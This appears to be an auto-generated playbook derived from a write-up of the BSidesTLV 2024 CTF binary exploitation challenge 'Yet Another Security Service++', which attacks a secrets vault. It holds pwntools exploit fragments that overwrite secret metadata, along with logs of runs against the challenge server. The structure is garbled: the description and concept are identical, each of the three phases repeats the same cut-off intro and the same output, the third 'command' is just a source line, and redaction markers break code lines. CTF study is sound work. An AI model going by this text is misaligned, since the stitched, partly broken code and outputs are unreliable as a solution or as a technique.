# Yet Another Security Service++

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD1446026926B0C0`
> Repository: Dvd848/CTFs
> Original path: 2024_BSidesTLV/Yet_Another_Security_Service++.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2024_BSidesTLV/Yet_Another_Security_Service++.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2024 BSidesTLV
**Difficulty:** 

## Description

Welcome to our new security services! You can trust us to keep your secrets safely on our online vault. Click to expand source code Contents of challenge.h: Contents of challenge.c:

## Concept

Welcome to our new security services! You can trust us to keep your secrets safely on our online vault. Click to expand source code Contents of challenge.h: Contents of challenge.c:

## Objective

Reproduce the documented solution for Yet Another Security Service++ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, pwntools, file, git

## Phases

### exploitation: Solution

The attached program implements a *Secrets Service*, allowing users to store and read back secrets based on a *Secret ID*. This is the third and last challenge from a series of challenges which share the same source code. Quick reminder: In the previous challenge we found a few vulnerabilities: We can leak Secret IDs of existing entries by exploiting incorrect NULL-termination logic: If we set a secret with SECRET_DATA_LEN characters and then read it back, the Secret ID of the subsequent secret

```python
# ... Fill the secret array first ...

    secret_id = flat([
        MetaData(0x1, 0x0, 0x0).to_bytes()[6:],              # Last 4 bytes of meta_data[37].seed
        MetaData(0x1, 0x0, 0x0).to_bytes(),                  # meta_data[38]: Valid,   Unencrypted, seed = 0
        MetaData(0x0, 0x0, 0x0).to_bytes()[:6]               # meta_data[39]: Invalid, Unencrypted, seed LSB = 0
    ])
    secret_data = MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 2 \
                + MetaData(0x0, 0xf, 0xffffffffffffffff).to_bytes()     \ 
                + MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 7
    set_secret(secret_id, False, secret_data)

    secret_id_replacement = b'SECRETID_REPLACEMENT'

    # Write "SECRETID_REPLACEMENT" to secret_list[42].secret_id, overwriting "enc"
    # secret_list[42].secret_data is unchanged
    set_secret(secret_id_replacement, False, b"\x00" * 100)

    secret_id = flat([
        MetaData(0x1, 0x0, 0x0).to_bytes()[6:],               # Last 4 bytes of meta_data[37].seed
        MetaData(0x1, 0x0, 0x0).to_bytes(),                   # meta_data[38]: Valid, Unencrypted, seed = 0
        MetaData(0x1, 0x0, 0x0).to_bytes()[:6]                # meta_data[39]: Valid, Unencrypted, seed LSB = 0
    ])
    secret_data = MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 2 \
                + MetaData(0x1, 0x0, 0xffffffffffffffff).to_bytes()     \
                + MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 7
    set_secret(secret_id, False, secret_data)

    secret = <REDACTED_SECRET>
    if (len(secret) == 0):
        log.info(f"Got empty secret")
    else:
        log.info(f"Got secret:<REDACTED_SECRET>")
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
Traceback (most recent call last):
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 152, in 
    secret = <REDACTED_SECRET>"enc")
             ^^^^^^^^^^^^^^^^^^
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 132, in get_secret
    raise RuntimeError(f"Can't read secret {secret_id}")
RuntimeError: Can't read secret b'enc'
[*] Closed connection to 0.cloud.chals.io port 11953
...
┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
[*] Got empty secret
[*] Closed connection to 0.cloud.chals.io port 11953
...
[*] Setting secret b'\x00\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00' data to

### exploitation: Solution (command 2)

The attached program implements a *Secrets Service*, allowing users to store and read back secrets based on a *Secret ID*. This is the third and last challenge from a series of challenges which share the same source code. Quick reminder: In the previous challenge we found a few vulnerabilities: We can leak Secret IDs of existing entries by exploiting incorrect NULL-termination logic: If we set a secret with SECRET_DATA_LEN characters and then read it back, the Secret ID of the subsequent secret

```python
# ... Fill the secret array first ...

    secret_id = flat([
        MetaData(0x1, 0x0, 0x0).to_bytes()[6:],              # Last 4 bytes of meta_data[37].seed (doesn't matter)
		MetaData(0x1, 0x1, 0x0).to_bytes(),                  # meta_data[38]: Valid, Unencrypted, seed = 0 (doesn't matter)
		MetaData(0x1, 0x0, 0x0).to_bytes()[:6]               # meta_data[39]: Valid, Unencrypted, seed prefix = 0 (doesn't matter)
    ])
    
    # Note: memcpy will stop copying after the 0x0 due to strnlen usage
    secret_data = MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 2 \
                + MetaData(0x0, 0xf, 0xffffffffffffffff).to_bytes()     \
                + MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 7

    print(f"Overriding meta_data[40:50] with:\n{hexdump(secret_data, width = 10, skip = False)}")
    set_secret(secret_id, False, secret_data)

    secret_id_replacement = b'SECRETID_REPLACEMENT'

    # Write "SECRETID_REPLACEMENT" to secret_list[42].secret_id, overwriting "enc"
    # secret_list[42].secret_data is unchanged
    set_secret(secret_id_replacement, False, b"\x00" * 100)

    secret = <REDACTED_SECRET>
    log.info(f"Got secret:<REDACTED_SECRET>")

    secret_id = flat([
        MetaData(0x1, 0x0, 0x0).to_bytes()[6:],              # Last 4 bytes of meta_data[37].seed (doesn't matter)
		MetaData(0x1, 0x1, 0x0).to_bytes(),                  # meta_data[38]: Valid, Unencrypted, seed = 0 (doesn't matter)
		MetaData(0x1, 0x0, 0x0).to_bytes()[:6]               # meta_data[39]: Valid, Unencrypted, seed prefix = 0 (doesn't matter)
    ])

    secret_data = MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 2 \
                + MetaData(0x1, 0x1, 0xFFFFFFFF03030303).to_bytes()            \
                + MetaData(0x1, 0xf, 0xffffffffffffffff).to_bytes() * 7
    print(f"Overriding meta_data[40:50] with:\n{hexdump(secret_data, width = 10, skip = False)}")
    set_secret(secret_id, False, secret_data)

    secret = <REDACTED_SECRET>
    log.info(f"Got secret:<REDACTED_SECRET>")
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
Traceback (most recent call last):
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 152, in 
    secret = <REDACTED_SECRET>"enc")
             ^^^^^^^^^^^^^^^^^^
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 132, in get_secret
    raise RuntimeError(f"Can't read secret {secret_id}")
RuntimeError: Can't read secret b'enc'
[*] Closed connection to 0.cloud.chals.io port 11953
...
┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
[*] Got empty secret
[*] Closed connection to 0.cloud.chals.io port 11953
...
[*] Setting secret b'\x00\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00' data to

### exploitation: Solution (command 3)

The attached program implements a *Secrets Service*, allowing users to store and read back secrets based on a *Secret ID*. This is the third and last challenge from a series of challenges which share the same source code. Quick reminder: In the previous challenge we found a few vulnerabilities: We can leak Secret IDs of existing entries by exploiting incorrect NULL-termination logic: If we set a secret with SECRET_DATA_LEN characters and then read it back, the Secret ID of the subsequent secret

```c
// zero one byte from the seed as hardening so if someone manage to
	// print it, they won't get all of it
	context.meta_data[idx].seed &= 0xffffffff00ffffff;
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
Traceback (most recent call last):
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 152, in 
    secret = <REDACTED_SECRET>"enc")
             ^^^^^^^^^^^^^^^^^^
  File "/media/sf_CTFs/bsides/Yet_Another_Security_Service++/exploit2.py", line 132, in get_secret
    raise RuntimeError(f"Can't read secret {secret_id}")
RuntimeError: Can't read secret b'enc'
[*] Closed connection to 0.cloud.chals.io port 11953
...
┌──(user@kali)-[/media/sf_CTFs/bsides/Yet_Another_Security_Service++]
└─$ python3 exploit2.py
[+] Opening connection to 0.cloud.chals.io on port 11953: Done
[*] Leaked ID: 'flag is not here' at entry 17
[*] Leaked ID: 'flag is not here' at entry 39
[*] Leaked ID: 'enc' at entry 42
[*] Got empty secret
[*] Closed connection to 0.cloud.chals.io port 11953
...
[*] Setting secret b'\x00\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00' data to

## Source

- Repository: `Dvd848/CTFs`
- Path: `2024_BSidesTLV/Yet_Another_Security_Service++.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2024_BSidesTLV/Yet_Another_Security_Service++.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
